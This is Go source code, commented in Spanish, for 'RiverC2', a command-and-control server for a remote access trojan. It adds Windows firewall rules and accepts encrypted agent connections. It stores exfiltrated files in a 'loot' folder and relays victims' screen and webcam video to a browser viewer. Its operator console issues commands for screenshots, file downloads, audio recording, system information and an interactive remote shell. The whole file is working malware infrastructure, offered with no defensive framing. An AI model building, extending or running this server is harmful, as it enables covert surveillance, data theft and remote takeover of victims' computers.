package main

import (
	"bufio"
	"encoding/binary"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"os/exec"
	"strings"
	"sync"
	"time"
)

var (
	clients       = make(map[string]*SecureConn)
	mu            sync.Mutex
	currentTarget string
	// Canal para transmitir los frames (Screen o Cam) al servidor HTTP
	frameChan = make(chan []byte, 10)
	// Canal para recibir respuestas de texto del agente
	shellDataChan = make(chan string, 10)
)

func main() {
	os.MkdirAll("./loot", 0755)
	
	// Intentar abrir el firewall (Requiere privilegios de Admin)
	openFirewall()

	// Iniciar todos los servicios de red
	go startTCPServer()   // C2 Principal (4444)
	go startHTTPServer()  // Recepción de archivos (8080)
	go startVideoServer() // Receptor de flujo binario (4445)
	go startViewServer()  // Visualizador MJPEG (8081)

	interactiveConsole()
}

func openFirewall() {
	fmt.Println("[*] Configurando reglas de Firewall...")
	// Intentar permitir puertos 4444, 4445, 8080, 8081
	ports := []string{"4444", "4445", "8080", "8081"}
	for _, p := range ports {
		exec.Command("netsh", "advfirewall", "firewall", "delete", "rule", "name=RiverC2_"+p).Run()
		exec.Command("netsh", "advfirewall", "firewall", "add", "rule", "name=RiverC2_"+p, "dir=in", "action=allow", "protocol=TCP", "localport="+p).Run()
	}
}

// --- VISUALIZADOR MJPEG ---
func startViewServer() {
	http.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "multipart/x-mixed-replace; boundary=frame")
		for frame := range frameChan {
			fmt.Fprintf(w, "--frame\r\nContent-Type: image/jpeg\r\nContent-Length: %d\r\n\r\n", len(frame))
			w.Write(frame)
			w.Write([]byte("\r\n"))
		}
	})
	fmt.Println("[VIEWER] Visualizador activo en http://localhost:8081")
	http.ListenAndServe(":8081", nil)
}

// --- MEJORA EN EL VIDEO SERVER (Evitar Lag) ---
func startVideoServer() {
	listener, err := net.Listen("tcp4", "0.0.0.0:4445")
	if err != nil {
		fmt.Printf("[!] Error VideoServer: %v\n", err)
		return
	}
	for {
		conn, err := listener.Accept()
		if err != nil {
			continue
		}

		go func(c net.Conn) {
			defer c.Close()
			for {
				var size int32
				// Sincronizado con el C++ (BigEndian = Network Byte Order)
				if err := binary.Read(c, binary.BigEndian, &size); err != nil {
					break
				}

				if size <= 0 || size > 10*1024*1024 {
					break
				} // Protección contra datos corruptos (máx 10MB)

				buf := make([]byte, size)
				if _, err := io.ReadFull(c, buf); err != nil {
					break
				}

				// Enviamos el frame. Si el canal está lleno, descartamos el más viejo
				// para mantener el streaming en TIEMPO REAL.
				select {
				case frameChan <- buf:
				default:
					// Si el visualizador no puede seguir el ritmo, vaciamos un slot
					select {
					case <-frameChan:
					default:
					}
					frameChan <- buf
				}
			}
		}(conn)
	}
}

// --- GESTIÓN DE ARCHIVOS ---
func startHTTPServer() {
	http.HandleFunc("/upload", func(w http.ResponseWriter, r *http.Request) {
		name := r.URL.Query().Get("name")
		if name == "" {
			return
		}
		file, err := os.Create("./loot/" + name)
		if err != nil {
			return
		}
		defer file.Close()
		io.Copy(file, r.Body)
		fmt.Printf("\n[+] Archivo exfiltrado: %s\nRiverC2 > ", name)
	})
	fmt.Println("[SERVIDOR] HTTP de archivos en puerto 8080.")
	http.ListenAndServe(":8080", nil)
}

// --- C2 PRINCIPAL ---
func startTCPServer() {
	listener, err := net.Listen("tcp4", "0.0.0.0:4444")
	if err != nil {
		fmt.Printf("[!] Error C2 Server: %v\n", err)
		return
	}
	fmt.Println("[SERVIDOR] 'The River' activo en puerto 4444")
	for {
		conn, err := listener.Accept()
		if err != nil {
			continue
		}
		fmt.Printf("\n[*] NUEVA CONEXIÓN TCP DESDE: %s\nRiverC2 > ", conn.RemoteAddr())
		go handleNewConnection(conn)
	}
}

func handleNewConnection(conn net.Conn) {
	sConn, err := PerformHandshake(conn)
	if err != nil {
		fmt.Printf("\n[!] Error en Handshake (%s): %v\nRiverC2 > ", conn.RemoteAddr(), err)
		conn.Close()
		return
	}

	buf, err := sConn.ReadEncrypted()
	if err != nil {
		fmt.Printf("\n[!] Error leyendo ID (%s): %v\nRiverC2 > ", conn.RemoteAddr(), err)
		sConn.Close()
		return
	}
	id := strings.TrimSpace(string(buf))

	mu.Lock()
	clients[id] = sConn
	mu.Unlock()

	fmt.Printf("\n[*] AGENTE AUTENTICADO: %s (%s)\nRiverC2 > ", id, conn.RemoteAddr())

	for {
		msgBuf, err := sConn.ReadEncrypted()
		if err != nil {
			break
		}
		msg := string(msgBuf)
		shellDataChan <- strings.TrimSuffix(msg, "\b")
	}

	mu.Lock()
	delete(clients, id)
	if currentTarget == id {
		currentTarget = ""
	}
	mu.Unlock()
	fmt.Printf("\n[-] DESCONECTADO: %s\nRiverC2 > ", id)
}

// --- CONSOLA DE COMANDOS ---
func interactiveConsole() {
	scanner := bufio.NewScanner(os.Stdin)
	for {
		mu.Lock()
		prompt := "RiverC2"
		if currentTarget != "" {
			prompt = fmt.Sprintf("RiverC2 [%s]", currentTarget)
		}
		mu.Unlock()

		fmt.Printf("%s > ", prompt)
		if !scanner.Scan() {
			break
		}

		input := strings.TrimSpace(scanner.Text())
		args := strings.Fields(input)
		if len(args) == 0 {
			continue
		}

		switch args[0] {
		case "list":
			mu.Lock()
			fmt.Println("[*] Objetivos:")
			for name, c := range clients {
				fmt.Printf("  > %s [%s]\n", name, c.RemoteAddr())
			}
			mu.Unlock()

		case "target":
			if len(args) > 1 {
				mu.Lock()
				if _, ok := clients[args[1]]; ok {
					currentTarget = args[1]
					fmt.Printf("[*] Foco en: %s\n", currentTarget)
				}
				mu.Unlock()
			}

		case "screenshot":
			if sendCommand("screenshot") {
				fmt.Println("[*] Solicitando captura de pantalla...")
			}

		case "screen":
			if sendCommand("screen") {
				fmt.Println("[*] Iniciando stream de pantalla en tiempo real...")
				fmt.Println("[*] Ver en: http://localhost:8081")
			}

		case "download":
			if len(args) < 2 {
				fmt.Println("[!] Uso: download <ruta>")
				continue
			}
			path := strings.TrimSpace(strings.TrimPrefix(input, "download"))
			if sendCommand("down:" + path) {
				fmt.Printf("[*] Descargando: %s\n", path)
			}

		case "stream":
			if len(args) < 2 {
				fmt.Println("[!] Uso: stream <id_cam>")
				continue
			}
			if sendCommand(fmt.Sprintf("stream:%s", args[1])) {
				fmt.Println("[*] Iniciando stream de cámara... Ver en http://localhost:8081")
			}

		case "cam_list":
			if sendCommand("cam_list") {
				waitForResponse(5 * time.Second)
			}

		case "sysinfo":
			if sendCommand("sysinfo") {
				waitForResponse(5 * time.Second)
			}

		case "audio":
			if len(args) < 2 {
				fmt.Println("[!] Uso: audio <segundos>")
				continue
			}
			if sendCommand("audio:" + args[1]) {
				fmt.Printf("[*] Grabando %s segundos de audio...\n", args[1])
			}

		case "shell":
			runShell(scanner)

		case "exit":
			os.Exit(0)

		default:
			fmt.Println("[!] Comandos: list, target, screenshot, screen, download, stream, cam_list, sysinfo, audio, shell, exit")
		}
	}
}

func sendCommand(cmd string) bool {
	mu.Lock()
	sConn, ok := clients[currentTarget]
	mu.Unlock()
	if !ok {
		fmt.Println("[!] No hay target seleccionado.")
		return false
	}
	err := sConn.WriteEncrypted([]byte(cmd))
	return err == nil
}

func waitForResponse(timeout time.Duration) {
	select {
	case res := <-shellDataChan:
		fmt.Println(res)
	case <-time.After(timeout):
		fmt.Println("[!] Sin respuesta del agente.")
	}
}

// --- MEJORA EN LA LÓGICA DE SHELL ---
func runShell(scanner *bufio.Scanner) {
	mu.Lock()
	target := currentTarget
	sConn, ok := clients[target]
	mu.Unlock()
	if !ok {
		return
	}

	fmt.Printf("[*] Shell interactiva cifrada con %s. Escribe 'back' para salir.\n", target)

	// Limpiar respuestas antiguas que hayan quedado en el canal
	for len(shellDataChan) > 0 {
		<-shellDataChan
	}

	for {
		fmt.Printf("%s $ ", target)
		if !scanner.Scan() {
			break
		}
		cmd := scanner.Text()

		if strings.ToLower(cmd) == "back" {
			break
		}
		if cmd == "" {
			continue
		}

		// Enviar comando al agente
		err := sConn.WriteEncrypted([]byte("shell:" + cmd))
		if err != nil {
			fmt.Println("[!] Error de conexión.")
			break
		}

		// Esperar respuesta con timeout
		select {
		case res := <-shellDataChan:
			fmt.Println(res)
		case <-time.After(15 * time.Second): // Aumentado para comandos lentos
			fmt.Println("\n[!] El agente tarda demasiado en responder.")
		}
	}
}
